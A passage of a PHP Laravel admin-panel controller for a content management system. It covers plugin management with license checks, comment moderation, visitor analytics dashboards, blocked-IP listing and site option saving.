<?php

namespace Leazycms\Web\Http\Controllers;

use ZipArchive;
use Carbon\Carbon;
use Illuminate\Support\Str;
use Illuminate\Http\Request;
use Leazycms\Web\Models\BlockedIp;
use Leazycms\Web\Models\Post;
use Leazycms\Web\Models\Option;
use Leazycms\FLC\Models\Comment;
use Illuminate\Support\Facades\DB;
use App\Http\Controllers\Controller;
use Illuminate\Support\Facades\File;
use Leazycms\FLC\Models\File as Flc;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Facades\Artisan;
use Illuminate\Routing\Controllers\Middleware;
use Illuminate\Routing\Controllers\HasMiddleware;
use Leazycms\Web\Jobs\BackupExportJob;
use Leazycms\Web\Jobs\BackupImportJob;
use Illuminate\Support\Facades\Auth;

class PanelController extends Controller implements HasMiddleware
{
    public static function middleware(): array
    {
        return [
            new Middleware('auth')
        ];
    }

    function files()
    {
        abort_if(!is_main_domain(), 404);
        return view('cms::backend.files.index');
    }

    function globalMediaList(Request $request)
    {
        $query = \Leazycms\FLC\Models\File::query();
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            if (app()->has('tenant') && function_exists('tenant') && tenant()) {
                $tenant = tenant();
                $parkedDomain = \Illuminate\Support\Facades\Cache::rememberForever("tenant:{$tenant->id}:parked_domain", function () use ($tenant) {
                    return \Leazycms\Web\Models\Option::withoutGlobalScope('tenant')
                        ->where('tenant_id', $tenant->id)
                        ->where('name', 'parked_domain')
                        ->value('value') ?: '';
                });
                if ($parkedDomain === '')
                    $parkedDomain = null;
                $allowedHosts = array_values(array_filter([
                    $tenant->domain,
                    $parkedDomain,
                    $tenant->getAttribute('matched_parked_domain'),
                    $request->getHost()
                ]));
                $query->whereIn('host', $allowedHosts);
            } else {
                $query->where('host', $request->getHost());
            }
        } else {
            $query->where(function ($q) use ($request) {
                $q->where('host', $request->getHost())->orWhereNull('host');
            });
        }

        if ($request->filled('search')) {
            $query->where('file_name', 'like', '%' . $request->search . '%');
        }

        $paginator = $query->latest()->paginate(40);

        $paginator->getCollection()->transform(function ($item) {
            $fileSize = (int) ($item->file_size ?? 0);
            if ($fileSize <= 0 && !empty($item->file_path)) {
                $disk = $item->disk ?: config('filesystems.default');
                try {
                    $physicalSize = null;
                    if ($disk && \Illuminate\Support\Facades\Storage::disk($disk)->exists($item->file_path)) {
                        $physicalSize = (int) \Illuminate\Support\Facades\Storage::disk($disk)->size($item->file_path);
                    } elseif (\Illuminate\Support\Facades\Storage::disk('local')->exists($item->file_path)) {
                        $physicalSize = (int) \Illuminate\Support\Facades\Storage::disk('local')->size($item->file_path);
                    } elseif (\Illuminate\Support\Facades\Storage::disk('public')->exists($item->file_path)) {
                        $physicalSize = (int) \Illuminate\Support\Facades\Storage::disk('public')->size($item->file_path);
                    }
                    if ($physicalSize !== null && $physicalSize >= 0) {
                        $fileSize = $physicalSize;
                        $item->file_size = $physicalSize;
                        \Illuminate\Support\Facades\DB::table('files')->where('id', $item->id)->update(['file_size' => $physicalSize]);
                    }
                } catch (\Throwable $e) {}
            }
            $item->tag = md5($fileSize);
            return $item;
        });

        if ($request->filled('search')) {
            $extensions = $query->pluck('file_name')->map(function ($name) {
                return strtolower(pathinfo($name, PATHINFO_EXTENSION));
            })->unique()->filter()->values()->all();

            $data = $paginator->toArray();
            $data['search_extensions'] = $extensions;
            return response()->json($data);
        }

        return $paginator;
    }

    function blockedIps(Request $request, BlockedIp $blockedIp = null)
    {
        abort_if(!is_main_domain() || !$request->user()?->isAdmin(), 404);

        if ($request->isMethod('delete') && $blockedIp) {
            $removed = removeIpFromBlacklist($blockedIp->ip);
            return back()->with($removed ? 'success' : 'danger', $removed ? 'IP berhasil di-unblock' : 'IP tidak ditemukan di daftar blokir');
        }

        if ($request->isMethod('post')) {
            $data = BlockedIp::query()
                ->whereNull('unblocked_at')
                ->latest('blocked_at');

            return \Yajra\DataTables\Facades\DataTables::of($data)
                ->addIndexColumn()
                ->addColumn('location', function ($row) {
                    $location = collect([$row->country, $row->region])->filter()->implode(', ');
                    return $location ?: '-';
                })
                ->addColumn('device_info', function ($row) {
                    $html = '<small>';
                    $html .= '<b>Device:</b> ' . e($row->device ?: '-') . '<br>';
                    $html .= '<b>User Agent:</b> ' . e(str((string) $row->user_agent)->limit(120));
                    $html .= '</small>';
                    return $html;
                })
                ->addColumn('reason_text', function ($row) {
                    return '<small>' . e($row->reason ?: '-') . '</small>';
                })
                ->addColumn('blocked_date', function ($row) {
                    return $row->blocked_at
                        ? '<code>' . e($row->blocked_at->translatedFormat('d M Y H:i')) . '</code>'
                        : '-';
                })
                ->addColumn('action', function ($row) {
                    return '<div class="btn-group">'
                        . '<button onclick="deleteAlert(\'' . route('blocked-ip.destroy', $row->id) . '\')" class="btn btn-sm btn-warning"><i class="fa fa-unlock"></i></button>'
                        . '</div>';
                })
                ->rawColumns(['device_info', 'reason_text', 'blocked_date', 'action'])
                ->toJson();
        }

        return view('cms::backend.security.blocked-ips.index');
    }

    function logs()
    {
        admin_only();
        abort_if(!is_main_domain(), 404);

        if (!is_dir(public_path('vendor/log-viewer'))) {
            Artisan::call('vendor:publish', [
                '--tag' => 'log-viewer-assets',
                '--force' => true,
            ]);
        }

        return view('cms::backend.logs.index');
    }


    function plugins(Request $request)
    {
        admin_only();
        if ($request->isMethod('post')) {
            $pluginName = $request->plugin_name;
            $action = $request->action; // 'enable' or 'disable'

            if (config('modules.multisite_enabled') && !is_main_domain()) {
                $tenant = tenant();
                $tenantPlugins = is_string($tenant->plugins) ? json_decode($tenant->plugins, true) : ($tenant->plugins ?? []);

                if (!is_array($tenantPlugins)) {
                    $tenantPlugins = [];
                }

                if ($action == 'disable') {
                    $tenantPlugins = array_diff($tenantPlugins, [$pluginName]);
                } else {
                    // Verify purchase for tenant
                    $cloudKey = $this->getOrRegisterCloudKey();
                    if ($cloudKey) {
                        $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();
                        $verifyUrl = $cloudHost . "/api/verify-purchase?api_key=" . urlencode($cloudKey) . "&slug=" . urlencode($pluginName);
                        try {
                            $response = $this->cloudHttp()->get($verifyUrl);
                            if ($response->successful()) {
                                $verifyData = $response->json();
                                if (isset($verifyData['is_premium']) && $verifyData['is_premium']) {
                                    if (!isset($verifyData['valid']) || !$verifyData['valid']) {
                                        return back()->with('danger', 'Anda belum membeli lisensi untuk plugin ini.');
                                    }
                                }
                            }
                        } catch (\Exception $e) {
                            // fail silently or block
                        }
                    }

                    if (!in_array($pluginName, $tenantPlugins)) {
                        $tenantPlugins[] = $pluginName;
                    }
                }

                $tenant->plugins = array_values($tenantPlugins);
                $tenant->save();

                // Clear cache so the plugin loads immediately
                cache()->forget("tenant:model:" . $tenant->id);

                return back()->with('success', 'Status plugin berhasil diubah untuk domain Anda.');
            } else {
                $disabledPlugins = get_disabled_plugins();

                if ($action == 'disable') {
                    if (!in_array($pluginName, $disabledPlugins)) {
                        $disabledPlugins[] = $pluginName;
                    }

                    // Hapus opsi custom domain secara dinamis (fleksibel untuk semua plugin)
                    DB::table('options')
                        ->where('name', "{$pluginName}-domain")
                        ->delete();
                } else {
                    // Verify purchase if premium plugin
                    $cloudKey = $this->getOrRegisterCloudKey();
                    if ($cloudKey) {
                        $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();
                        $verifyUrl = $cloudHost . "/api/verify-purchase?api_key=" . urlencode($cloudKey) . "&slug=" . urlencode($pluginName);
                        try {
                            $response = $this->cloudHttp()->get($verifyUrl);
                            if ($response->successful()) {
                                $verifyData = $response->json();
                                if (isset($verifyData['is_premium']) && $verifyData['is_premium']) {
                                    if (!isset($verifyData['valid']) || !$verifyData['valid']) {
                                        return back()->with('danger', 'Anda belum membeli lisensi untuk plugin ini.');
                                    }
                                }
                            }
                        } catch (\Exception $e) {
                            // fail silently or block
                        }
                    }

                    $disabledPlugins = array_diff($disabledPlugins, [$pluginName]);
                }

                $match = ['name' => 'disabled_plugins'];
                $updateData = ['value' => json_encode(array_values($disabledPlugins)), 'autoload' => 1];

                if (config('modules.multisite_enabled') || app()->has('tenant')) {
                    $match['tenant_id'] = null;
                    $updateData['tenant_id'] = null;
                }

                DB::table('options')->updateOrInsert($match, $updateData);

                $mainHost = parse_url(config('app.url'), PHP_URL_HOST) ?: request()->getHttpHost();
                cache()->forget("tenant:master:{$mainHost}:options");
                cache()->forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
                cache()->forget("tenant:master:options");
                cache()->forget("default:options");
                return back()->with('success', 'Status plugin berhasil diubah secara global.');
            }
        }

        abort_if(!is_main_domain(), 404);

        $plugins = [];
        $disabledPlugins = get_disabled_plugins();

        if (File::exists(resource_path('plugins'))) {
            $pluginDirs = array_map('basename', File::directories(resource_path('plugins')));
            foreach ($pluginDirs as $dir) {
                $description = '-';
                $title = Str::title(str_replace('-', ' ', $dir));

                $version = null;
                $repository = null;

                $jsonPath = resource_path('plugins/' . $dir . '/plugin.json');
                if (File::exists($jsonPath)) {
                    $jsonString = File::get($jsonPath);
                    $jsonString = preg_replace('/^\xEF\xBB\xBF/', '', $jsonString);
                    $json = json_decode($jsonString, true);

                    if ($json) {
                        $title = $json['title'] ?? $title;
                        $description = $json['description'] ?? $description;
                        $version = $json['version'] ?? null;
                        $repository = $json['repository'] ?? null;
                    }
                }

                $plugins[] = [
                    'name' => $dir,
                    'title' => $title,
                    'description' => $description,
                    'version' => $version,
                    'repository' => $repository,
                    'status' => !in_array($dir, $disabledPlugins)
                ];
            }
        }


        return view('cms::backend.plugins.index', compact('plugins'));
    }

    function menu_target(Request $request)
    {
        $search = $request->q ? strip_tags($request->q) : null;
        $type = collect(get_module())->where('web.detail', '=', true)->pluck('name')->toArray();
        return query()
            ->whereIn('type', $type)
            ->select('url', 'title')
            ->where('title', 'like', "%{$search}%")
            ->orWhere('url', 'like', "{$search}%")
            ->published()
            ->limit(10)
            ->get();
    }
    /**
     * Admin boleh mengelola semua komentar; user lain hanya komentar pada post miliknya.
     */
    protected function canManageCommentsOf($commentable, $user): bool
    {
        if ($user->isAdmin()) {
            return true;
        }
        return $commentable instanceof Post && (int) $commentable->user_id === (int) $user->id;
    }

    function get_comments(Request $request, Post $post)
    {
        abort_if(!$this->canManageCommentsOf($post, $request->user()), 403, 'Akses terbatas');
        $comments = $post->comments()->latest()->paginate(2);
        return response()->json([
            'title' => $post->title,
            'comments' => $comments->items(),
            'current_page' => $comments->currentPage(),
            'last_page' => $comments->lastPage(),
            'total' => $comments->total()
        ]);
    }
    function comments(Request $request, Comment $comment)
    {
        $authUser = $request->user();
        if ($request->isMethod('delete')) {
            abort_if(!$comment->exists, 404);
            abort_if(!$this->canManageCommentsOf($comment->commentable, $authUser), 403, 'Akses terbatas');
            $comment->delete();
        }

        if ($request->isMethod('post')) {
            // Handle reply
            if ($request->input('action') === 'reply') {
                $validated = $request->validate([
                    'parent_id' => 'required|exists:comments,id',
                    'content' => 'required|string|max:500',
                ]);
                $parent = Comment::findOrFail($request->parent_id);
                abort_if(!$this->canManageCommentsOf($parent->commentable, $authUser), 403, 'Akses terbatas');
                $parent->childs()->create([
                    'user_id' => Auth::id(),
                    // Disimpan dengan format yang sama seperti komentar publik (tanpa HTML)
                    // karena dirender mentah di tabel admin dan halaman publik.
                    'content' => nl2br(strip_tags($validated['content'])),
                    'name' => Auth::user()->name,
                    'email' => Auth::user()->email,
                    'reference' => $parent->reference,
                    'status' => 'publish',
                    'ip' => $request->ip(),
                    'commentable_type' => $parent->commentable_type,
                    'commentable_id' => $parent->commentable_id,
                ]);
                return response()->json(['success' => true]);
            }
            // Handle toggle status
            if ($request->input('action') === 'toggle-status') {
                $validated = $request->validate([
                    'comment_id' => 'required|exists:comments,id',
                ]);
                $target = Comment::findOrFail($validated['comment_id']);
                abort_if(!$this->canManageCommentsOf($target->commentable, $authUser), 403, 'Akses terbatas');
                $target->status = $target->status === 'publish' ? 'draft' : 'publish';
                $target->save();
                return response()->json(['success' => true, 'new_status' => $target->status]);
            }
            $data = Comment::with('user', 'childs')->whereNull('parent_id')->latest();
            if (!$authUser->isAdmin()) {
                $data->where('commentable_type', Post::class)
                    ->whereIn('commentable_id', Post::query()->select('id')->where('user_id', $authUser->id));
            }
            return \Yajra\DataTables\Facades\DataTables::of($data)
                ->addIndexColumn()
                ->filter(
                    function ($instance) use ($request) {}
                )
                ->addColumn('created_at', function ($row) {
                    return '<code>' . Carbon::parse($row->created_at)->diffForHumans() . '</code>';
                })
                ->addColumn('content', function ($row) {
                    $html = '<p>' . $row->content . '</p>';
                    if ($row->childs->count()) {
                        foreach ($row->childs as $child) {
                            $statusBadge = $child->status === 'publish' ? 'badge-success' : 'badge-warning';
                            $html .= '<div class="ml-2 mt-2 pl-1 border-l-2 border-info" id="reply-' . $child->id . '">';
                            $html .= '<div class="d-flex align-items-center mb-1">';
                            $html .= '<small class="text-info mr-2"><i class="fa fa-reply"></i> Admin</small>';
                            $html .= '<span class="badge ' . $statusBadge . '">' . e(strtoupper((string) $child->status)) . '</span>';
                            $html .= '</div>';
                            $html .= '<p class="mb-1 small">' . $child->content . '</p>';
                            $html .= '<div class="small">';
                            $html .= '<i onclick="toggleCommentStatus(' . $child->id . ')" class="pointer fa ' . ($child->status === 'publish' ? 'text-danger fa-save' : 'text-success fa-globe') . ' mr-1">';
                            $html .= '</i>';
                            $html .= '<i onclick="deleteAlert(\'' . route('comments', $child->id) . '\')" class="fa fa-trash-alt text-danger pointer"></i>';
                            $html .= '</div>';
                            $html .= '</div>';
                        }
                    }
                    return $html;
                })
                ->addColumn('reference', function ($row) {
                    $ref = (string) $row->reference;
                    $safeHref = preg_match('#^https?://#i', $ref) ? e($ref) : '#';
                    return '<a target="_blank" rel="noopener noreferrer" href="' . $safeHref . '">' . e($ref) . '</a>';
                })
                ->addColumn('sender', function ($row) {
                    $sender = "<small>";
                    $sender .= '<i class="fa fa-user"></i> ' . e($row->name);
                    $sender .= '<br><i class="fa fa-envelope"></i> ' . e($row->email ?? '-');
                    $sender .= '<br><i class="fa fa-link"></i> ' . e($row->link ?? '-');
                    $sender .= '<br><i class="fa fa-globe"></i> ' . e($row->ip ?? '-');
                    $sender .= "</small>";

                    return $sender;
                })
                ->addColumn('status', function ($row) {
                    return '<span class="badge badge-' . ($row->status === 'publish' ? 'success' : 'warning') . '">' . strtoupper($row->status) . '</span>';
                })
                ->addColumn('action', function ($row) {
                    $btn = '<div class="btn-group">';
                    $btn .= '<button onclick="openReplyModal(' . $row->id . ')" class="btn btn-sm btn-info"> <i class="fas fa-reply" title="Balas Komentar"></i> </button>';
                    $btn .= '<button onclick="toggleCommentStatus(' . $row->id . ')" class="btn btn-sm btn-' . ($row->status === 'publish' ? 'warning' : 'success') . '">';
                    $btn .= $row->status === 'publish' ? 'Draft' : 'Publish';
                    $btn .= '</button>';
                    $btn .= '<button onclick="deleteAlert(\'' . route('comments', $row->id) . '\')" class="btn btn-sm btn-danger fa fa-trash-alt"></button>';
                    $btn .= '</div>';
                    return $btn;
                })
                ->rawColumns(['created_at', 'sender', 'action', 'content', 'DT_RowIndex', 'reference', 'status'])
                ->toJson();
        }

        return view('cms::backend.comments.index');
    }
    protected function toDashboard($request)
    {
        if (!$request->segment(2))
            return to_route('panel.dashboard')->send();
    }
    function index(Request $request)
    {

        $user = $request->user();

        $type_list = collect(get_module())->where('name', '!=', 'media')->pluck('name')->toArray();
        if (config('modules.multisite_enabled') && app()->has('tenant')) {
            $disallowedModules = tenant()->modules ?? [];
            if (is_string($disallowedModules)) {
                $disallowedModules = json_decode($disallowedModules, true) ?? [];
            }
            if (is_array($disallowedModules) && count($disallowedModules) > 0) {
                $type_list = array_diff($type_list, $disallowedModules);
            }
        }

        $posts = $user->isAdmin()
            ? Post::whereIn('type', $type_list)->selectRaw('type, COUNT(*) as count')->groupBy('type')->pluck('count', 'type')->toArray()
            : Post::whereBelongsTo($user)->whereIn('type', $type_list)->selectRaw('type, COUNT(*) as count')->groupBy('type')->pluck('count', 'type')->toArray();
        $select = ['created_at', 'id', 'user_id', 'status', 'type', 'title', 'slug'];
        if (config('modules.multisite_enabled') && is_main_domain()) {
            $select[] = 'tenant_id';
        }
        $lastpublish = Post::select($select)
            ->with('user');
if(!is_main_domain()){
            $lastpublish->whereIn('type', $type_list);
}
        if (config('modules.multisite_enabled') && is_main_domain()) {
            $lastpublish->with('tenant');
        }
        $lastpublish = $lastpublish->latest('created_at')->limit(5)->get();

        if ($request->ajax() && $request->has('visitor_stats')) {
            return $this->visitor($request);
        }

        return view('cms::backend.dashboard', [
            'latest' => $lastpublish,
            'type' => $user->isAdmin() ? collect(get_module())->whereIn('name', $type_list)->sortBy('position') : collect(get_module())->whereIn('name', $type_list)->whereIn('name', $user->get_modules->pluck('module')->toArray())->where('public', true)->sortBy('position'),
            'posts' => $posts,
        ]);
    }

    public function visitor(Request $request)
    {
        $domain = $request->get('domain');

        $tenantId = (!is_main_domain() && app()->has('tenant')) ? tenant()->id : null;
        $showDomain = config('modules.multisite_enabled') && is_main_domain() && empty($domain);

        $domains = DB::table('analytics_daily')
            ->select('domain')
            ->distinct()
            ->when($tenantId, fn($q) => $q->where('tenant_id', $tenantId))
            ->pluck('domain');

        // Filter Bulan & Tahun
        $availableYears = DB::table('analytics_daily')
            ->selectRaw('DISTINCT YEAR(date) as year')
            ->when($tenantId, fn($q) => $q->where('tenant_id', $tenantId))
            ->pluck('year')
            ->filter()
            ->map(fn($y) => (int) $y)
            ->toArray();

        $currentYear = (int) date('Y');
        if (!in_array($currentYear, $availableYears)) {
            $availableYears[] = $currentYear;
        }
        rsort($availableYears);

        $selectedYear = (int) $request->input('year', $currentYear);
        if ($selectedYear < 2000 || $selectedYear > 2100) {
            $selectedYear = $currentYear;
        }

        $selectedMonth = $request->input('month', date('m'));
        $months = [
            '01' => 'Januari',
            '02' => 'Februari',
            '03' => 'Maret',
            '04' => 'April',
            '05' => 'Mei',
            '06' => 'Juni',
            '07' => 'Juli',
            '08' => 'Agustus',
            '09' => 'September',
            '10' => 'Oktober',
            '11' => 'November',
            '12' => 'Desember',
        ];

        if ($selectedMonth && $selectedMonth !== 'all') {
            $monthNum = (int) $selectedMonth;
            if ($monthNum >= 1 && $monthNum <= 12) {
                $selectedMonth = str_pad($monthNum, 2, '0', STR_PAD_LEFT);
                $rangeStart = Carbon::create($selectedYear, $monthNum, 1)->startOfMonth()->toDateString();
                $rangeEnd = Carbon::create($selectedYear, $monthNum, 1)->endOfMonth()->toDateString();
            } else {
                $selectedMonth = date('m');
                $rangeStart = Carbon::create($selectedYear, (int) $selectedMonth, 1)->startOfMonth()->toDateString();
                $rangeEnd = Carbon::create($selectedYear, (int) $selectedMonth, 1)->endOfMonth()->toDateString();
            }
        } else {
            $selectedMonth = 'all';
            $rangeStart = Carbon::create($selectedYear, 1, 1)->startOfYear()->toDateString();
            $rangeEnd = Carbon::create($selectedYear, 12, 31)->endOfYear()->toDateString();
        }

        $visitorsQuery = DB::table('analytics_visitors')
            ->where('last_seen_at', '>=', now()->subMinutes(5));

        if ($domain) {
            $visitorsQuery->where('domain', $domain);
        }

        if ($tenantId) {
            $visitorsQuery->where('tenant_id', $tenantId);
        }

        $realtimeVisitors = $visitorsQuery->count();

        $dailyQuery = DB::table('analytics_daily')
            ->whereBetween('date', [$rangeStart, $rangeEnd]);

        if ($domain) {
            $dailyQuery->where('domain', $domain);
        }

        if ($tenantId) {
            $dailyQuery->where('tenant_id', $tenantId);
        }

        $uniqueToday = DB::table('analytics_daily')
            ->when($domain, fn($q) => $q->where('domain', $domain))
            ->when($tenantId, fn($q) => $q->where('tenant_id', $tenantId))
            ->where('date', today()->toDateString())
            ->where('type', 'unique_total')
            ->where('key', 'site')
            ->sum('count') ?? 0;

        $totalViews = (clone $dailyQuery)
            ->where('type', 'page_view')
            ->sum('count') ?? 0;

        $uniquePeriod = (clone $dailyQuery)
            ->where('type', 'unique_total')
            ->where('key', 'site')
            ->sum('count') ?? 0;

        $topPagesQuery = (clone $dailyQuery)
            ->where('type', 'page_view');

        if ($showDomain) {
            $topPagesQuery
                ->select('domain', 'key', DB::raw('SUM(count) as total'))
                ->groupBy('domain', 'key');
        } else {
            $topPagesQuery
                ->select('key', DB::raw('SUM(count) as total'))
                ->groupBy('key');
        }

        $topPages = $topPagesQuery
            ->orderByDesc('total')
            ->limit(10)
            ->get();

        $top404Query = (clone $dailyQuery)
            ->where('type', '404');

        if ($showDomain) {
            $top404Query
                ->select('domain', 'key', DB::raw('SUM(count) as total'))
                ->groupBy('domain', 'key');
        } else {
            $top404Query
                ->select('key', DB::raw('SUM(count) as total'))
                ->groupBy('key');
        }

        $top404 = $top404Query
            ->orderByDesc('total')
            ->limit(10)
            ->get();

        $total404 = (clone $dailyQuery)
            ->where('type', '404')
            ->sum('count') ?? 0;

        $topKeywordsQuery = (clone $dailyQuery)
            ->where('type', 'search');

        if ($showDomain) {
            $topKeywordsQuery
                ->select('domain', 'key', DB::raw('SUM(count) as total'))
                ->groupBy('domain', 'key');
        } else {
            $topKeywordsQuery
                ->select('key', DB::raw('SUM(count) as total'))
                ->groupBy('key');
        }

        $topKeywords = $topKeywordsQuery
            ->orderByDesc('total')
            ->limit(10)
            ->get();

        $topReferrersQuery = (clone $dailyQuery)
            ->where('type', 'referrer');

        if ($showDomain) {
            $topReferrersQuery
                ->select('domain', 'key', DB::raw('SUM(count) as total'))
                ->groupBy('domain', 'key');
        } else {
            $topReferrersQuery
                ->select('key', DB::raw('SUM(count) as total'))
                ->groupBy('key');
        }

        $topReferrers = $topReferrersQuery
            ->orderByDesc('total')
            ->limit(10)
            ->get();

        $devices = (clone $dailyQuery)
            ->select('key', DB::raw('SUM(count) as total'))
            ->where('type', 'device')
            ->groupBy('key')
            ->orderByDesc('total')
            ->get();

        if ($selectedMonth === 'all') {
            $pageChart = (clone $dailyQuery)
                ->select(DB::raw('SUBSTRING(date, 1, 7) as date'), DB::raw('SUM(count) as total'))
                ->where('type', 'page_view')
                ->groupBy(DB::raw('SUBSTRING(date, 1, 7)'))
                ->orderBy('date')
                ->get();
        } else {
            $pageChart = (clone $dailyQuery)
                ->select('date', DB::raw('SUM(count) as total'))
                ->where('type', 'page_view')
                ->groupBy('date')
                ->orderBy('date')
                ->get();
        }

        // TOP COUNTRIES
        $topCountriesQuery = (clone $dailyQuery)
            ->where('type', 'country');

        if ($showDomain) {
            $topCountriesQuery
                ->select('domain', 'key', DB::raw('SUM(count) as total'))
                ->groupBy('domain', 'key');
        } else {
            $topCountriesQuery
                ->select('key', DB::raw('SUM(count) as total'))
                ->groupBy('key');
        }

        $topCountries = $topCountriesQuery
            ->orderByDesc('total')
            ->limit(10)
            ->get();

        $totalCountriesCount = (clone $dailyQuery)
            ->where('type', 'country')
            ->distinct('key')
            ->count('key');

        $deviceSummary = DB::table('analytics_daily')
            ->select('key', DB::raw('SUM(count) as total'))
            ->where('type', 'device')
            ->when($domain, function ($q) use ($domain) {
                $q->where('domain', $domain);
            })
            ->when($tenantId, function ($q) use ($tenantId) {
                $q->where('tenant_id', $tenantId);
            })
            ->whereBetween('date', [$rangeStart, $rangeEnd])
            ->groupBy('key')
            ->orderByDesc('total')
            ->get();

        $onlineCountries = (clone $visitorsQuery)
            ->select('country', DB::raw('COUNT(*) as total'))
            ->groupBy('country')
            ->orderByDesc('total')
            ->get()
            ->groupBy(function ($item) {
                return !empty(trim((string) $item->country)) ? $item->country : 'Unknown';
            })
            ->map(function ($group, $countryName) {
                return (object) [
                    'country' => $countryName,
                    'total' => $group->sum('total'),
                ];
            })
            ->values()
            ->sortByDesc('total');

        $realtimeList = DB::table('analytics_visitors')
            ->select('domain', 'current_page', 'device', 'referrer', 'ip', 'last_seen_at', 'user_agent', 'country', 'region', 'city')
            ->when($domain, function ($q) use ($domain) {
                $q->where('domain', $domain);
            })
            ->when($tenantId, function ($q) use ($tenantId) {
                $q->where('tenant_id', $tenantId);
            })
            ->where('last_seen_at', '>=', now()->subMinutes(5))
            ->orderByDesc('last_seen_at')
            ->get();

        return view('cms::backend.visitorchart', [
            'domain' => $domain,
            'realtimeList' => $realtimeList,
            'realtimeVisitors' => $realtimeVisitors,
            'onlineCountries' => $onlineCountries,
            'topCountries' => $topCountries,
            'totalCountriesCount' => $totalCountriesCount,
            'uniqueToday' => $uniqueToday,
            'totalViews' => $totalViews,
            'uniquePeriod' => $uniquePeriod,
            'topPages' => $topPages,
            'top404' => $top404,
            'total404' => $total404,
            'topKeywords' => $topKeywords,
            'topReferrers' => $topReferrers,
            'devices' => $devices,
            'pageChart' => $pageChart,
            'domains' => $domains,
            'deviceSummary' => $deviceSummary,
            'currentDomain' => $domain,
            'showDomain' => $showDomain,
            'selectedMonth' => $selectedMonth,
            'selectedYear' => $selectedYear,
            'availableYears' => $availableYears,
            'months' => $months,
            'rangeStart' => $rangeStart,
            'rangeEnd' => $rangeEnd,
        ]);
    }
    function generate_key()
    {

        $key = Str::random(32);
        rewrite_env(['ENV_KEY' => $key]);
        return $key;
    }
    public function apikey(Request $request)
    {
        admin_only();


        if ($request->isMethod('post')) {

            $envKey = config('modules.env_key');

            $wasEncrypted = file_exists(base_path('.env.encrypted'));
            // Jika terenkripsi → decrypt dulu
            if ($wasEncrypted) {
                Artisan::call('env:decrypt', [
                    '--force' => true,
                    '--key' => $envKey,
                ]);
            }

            if (app()->configurationIsCached()) {
                Artisan::call('config:clear');
                $key = $this->generate_key();
                Artisan::call('config:cache');
                if ($wasEncrypted) {
                    Artisan::call('env:encrypt', [
                        '--force' => true,
                        '--key' => $key,
                    ]);
                    $envFile = base_path('.env');
                    if (file_exists($envFile)) {
                        unlink($envFile);
                    }
                }
            } else {
                $this->generate_key();
            }



            return to_route('apikey')->with('success', 'APP_KEY berhasil digenerate ulang!');
        }
        return view('cms::backend.apikey', ['key' => config('modules.env_key') ? md5(enc64(config('modules.env_key'))) : null]);
    }
    public function option(Request $request, $slug = null)
    {

        $data = config('modules.config.option.' . _us($slug));
        if (empty($data) || $data && $slug == 'template') {
            return abort('404');
        }

        if ($request->isMethod('post')) {
            $option = new Option;
            $gagal = [];
            foreach ($data as $field) {
                $isArrayTable = false;
                if (is_array($field) && !isset($field[0])) {
                    $fieldName = array_key_first($field);
                    $fieldMeta = $field[$fieldName];
                    $isArrayTable = true;
                    $fieldType = 'array';
                } elseif (isset($field[0]) && (isset($field[1]) && ($field[1] === 'array' || $field[1] === 'table' || (is_array($field[1]) && !isset($field[1]['type']) && !is_string($field[1][0] ?? null))))) {
                    $fieldName = $field[0];
                    $fieldMeta = $field[1];
                    $isArrayTable = true;
                    $fieldType = 'array';
                } elseif (isset($field[0]) && is_array($field[1] ?? null) && ($field[1]['type'] ?? '') === 'array') {
                    $fieldName = $field[0];
                    $fieldMeta = $field[1];
                    $isArrayTable = true;
                    $fieldType = 'array';
                } else {
                    $fieldName = $field[0] ?? '';
                    $fieldMeta = $field[1] ?? 'text';
                    $fieldType = is_array($fieldMeta) ? ($fieldMeta['type'] ?? 'text') : (is_object($fieldMeta) ? ($fieldMeta->type ?? 'text') : $fieldMeta);
                }

                if ($fieldType === 'break') {
                    continue;
                }
                $key = _us($fieldName);
                if (config('modules.multisite_enabled') && !is_main_domain() && function_exists('disallow_option_key') && disallow_option_key($key)) {
                    continue;
                }

                if ($isArrayTable || $fieldType === 'array') {
                    $rawRows = $request->input($key);
                    $cleanRows = [];
                    if (is_array($rawRows)) {
                        foreach ($rawRows as $rItem) {
                            if (is_array($rItem)) {
                                $hasContent = false;
                                $cleanItem = [];
                                foreach ($rItem as $subK => $subV) {
                                    $valStr = is_string($subV) ? trim(strip_tags($subV)) : $subV;
                                    $cleanItem[$subK] = $valStr;
                                    if ($valStr !== null && $valStr !== '') {
                                        $hasContent = true;
                                    }
                                }
                                if ($hasContent) {
                                    $cleanRows[] = $cleanItem;
                                }
                            }
                        }
                    }
                    $val = !empty($cleanRows) ? json_encode(array_values($cleanRows), JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) : null;
                    $option->updateOrCreate(['name' => $key], ['value' => $val, 'autoload' => 1]);
                } elseif ($fieldType == 'file' || $fieldType == 'image') {
                    $mimeType = is_array($fieldMeta) ? ($fieldMeta['mime_type'] ?? null) : (is_object($fieldMeta) ? ($fieldMeta->mime_type ?? null) : ($field[2] ?? null));
                    if ($request->hasFile($key)) {
                        $defaultMimes = $fieldType == 'image' ? ['image/gif', 'image/jpeg', 'image/png', 'image/webp', 'image/svg+xml'] : explode(',', allow_mime());
                        $value = (new Flc)->addFile([
                            'file' => $request->file($key),
                            'purpose' => $key,
                            'mime_type' => !empty($mimeType) ? (is_array($mimeType) ? $mimeType : explode(',', $mimeType)) : $defaultMimes,
                            'self_upload' => true,
                        ]);
                        // Unggahan gagal tidak boleh mengosongkan berkas yang sudah ada
                        if (!$value) {
                            $gagal[$key] = str($fieldName)->headline() . ' gagal diunggah. Periksa jenis dan ukuran berkasnya.';
                            continue;
                        }
                        $option->updateOrCreate(['name' => $key], ['value' => $value, 'autoload' => 1]);
                    } elseif ($request->request->has($key)) {
                        // Path dari media library, atau string kosong (jadi null) saat file dihapus.
                        // Input file yang tidak diisi hanya ada di $_FILES, jadi tidak masuk cabang ini.
                        $raw = $request->request->get($key);
                        $value = is_string($raw) && trim($raw) !== '' ? strip_tags(trim($raw)) : null;
                        $option->updateOrCreate(['name' => $key], ['value' => $value, 'autoload' => 1]);
                    }
                } elseif ($fieldType === 'toggle') {
                    $rawVal = $request->input($key);
                    $valLower = strtolower(trim((string)$rawVal));
                    $isTrue = in_array($valLower, ['true', '1', 'on', 'yes'], true) || $rawVal === true;
